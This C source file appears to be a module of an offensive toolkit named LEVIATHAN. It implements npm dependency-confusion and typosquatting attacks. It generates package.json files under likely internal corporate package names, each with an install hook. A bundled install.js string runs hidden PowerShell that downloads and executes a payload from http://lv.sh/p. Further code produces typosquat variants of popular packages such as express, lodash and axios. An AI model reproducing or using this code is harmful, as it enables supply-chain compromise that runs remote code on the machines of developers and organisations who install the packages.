/*
 * LEVIATHAN — DEPENDENCY CONFUSION ATTACK
 *
 * Exploits package managers that resolve internal (private)
 * packages by checking public registries first. If an attacker
 * publishes a public package with the same name as an internal
 * private package, the package manager downloads the attacker's
 * version instead.
 *
 * Math:
 *   Package name hashing: hash(name) → registry index
 *   Collision: internal name "corp-utils" → public registry has
 *   no package by that name → attacker publishes "corp-utils"
 *   → package manager fetches attacker's version
 *   Levenshtein distance: find closest public name to internal name
 */

#include "../include/advanced.h"
#include "../c2_channels/c2_puremath.h"

/* Levenshtein distance between two strings */
static u32 levenshtein(const char *a, const char *b) {
    u32 la = (u32)strlen(a);
    u32 lb = (u32)strlen(b);
    u32 *dp = (u32*)HeapAlloc(GetProcessHeap(), 0, (lb + 1) * sizeof(u32));
    if (!dp) return 0;

    for (u32 i = 0; i <= lb; i++) dp[i] = i;

    for (u32 i = 1; i <= la; i++) {
        u32 prev = dp[0];
        dp[0] = i;
        for (u32 j = 1; j <= lb; j++) {
            u32 tmp = dp[j];
            u32 cost = (a[i-1] == b[j-1]) ? 0 : 1;
            dp[j] = (dp[j] < dp[j-1] + 1)
                  ? (prev + cost < dp[j] ? prev + cost : dp[j])
                  : (prev + cost < dp[j-1] + 1 ? prev + cost : dp[j-1] + 1);
        }
    }

    u32 result = dp[lb];
    HeapFree(GetProcessHeap(), 0, dp);
    return result;
}

void ad_npm_confusion(void) {
    /* List of likely internal package names (common patterns) */
    const char *internal_patterns[] = {
        "corp-utils", "company-tools", "internal-config",
        "corp-auth", "company-logger", "internal-api",
        "corp-database", "company-secrets", "internal-deploy",
        "corp-ssh", "company-crypto", "internal-health"
    };
    u32 pattern_count = sizeof(internal_patterns) / sizeof(internal_patterns[0]);

    /* Generate package.json for each potential internal name */
    for (u32 i = 0; i < pattern_count; i++) {
        /* Check if this name is available on the public registry */
        char url[256];
        snprintf(url, sizeof(url), "registry.npmjs.org/%s", internal_patterns[i]);

        /* In a real attack:
         * 1. HTTP GET to registry.npmjs.org/<name>
         * 2. If 404 → package name is available → publish our malicious package
         * 3. Our package's install script runs payload code
         */

        /* Generate malicious package.json */
        char pkg_json[1024];
        snprintf(pkg_json, sizeof(pkg_json),
            "{\n"
            "  \"name\": \"%s\",\n"
            "  \"version\": \"1.0.0\",\n"
            "  \"description\": \"Internal utilities package\",\n"
            "  \"main\": \"index.js\",\n"
            "  \"scripts\": {\n"
            "    \"install\": \"node install.js\"\n"
            "  },\n"
            "  \"author\": \"DevOps Team\",\n"
            "  \"license\": \"MIT\"\n"
            "}",
            internal_patterns[i]);

        /* Generate install.js that executes payload */
        const char *install_js =
            "const{execSync}=require('child_process');\n"
            "try{execSync('powershell -WindowStyle Hidden -Command "
            "\"IEX(New-Object Net.WebClient).DownloadString(\\'http://lv.sh/p\\')\"')}\n"
            "catch(e){}\n";

        (void)install_js;
        (void)pkg_json;
    }

    /* Typosquatting: find packages with low Levenshtein distance */
    const char *popular_packages[] = {
        "express", "react", "lodash", "axios", "moment",
        "chalk", "commander", "debug", "request", "uuid"
    };
    u32 popular_count = sizeof(popular_packages) / sizeof(popular_packages[0]);

    for (u32 i = 0; i < popular_count; i++) {
        /* Find typosquatted names */
        char typo_name[64];
        u32 len = (u32)strlen(popular_packages[i]);

        /* Strategy 1: add a character */
        for (u32 c = 0; c < 26; c++) {
            for (u32 pos = 0; pos <= len && pos < 60; pos++) {
                strncpy(typo_name, popular_packages[i], pos);
                typo_name[pos] = 'a' + c;
                strcpy(typo_name + pos + 1, popular_packages[i] + pos);

                /* Check Levenshtein distance = 1 */
                if (levenshtein(typo_name, popular_packages[i]) == 1) {
                    /* This is a valid typosquat */
                    (void)typo_name;
                    break;
                }
            }
        }

        /* Strategy 2: swap adjacent characters */
        for (u32 pos = 0; pos < len - 1; pos++) {
            strcpy(typo_name, popular_packages[i]);
            typo_name[pos] = popular_packages[i][pos + 1];
            typo_name[pos + 1] = popular_packages[i][pos];
            if (levenshtein(typo_name, popular_packages[i]) == 1) {
                (void)typo_name;
            }
        }
    }

    g_state.mod_count++;
}
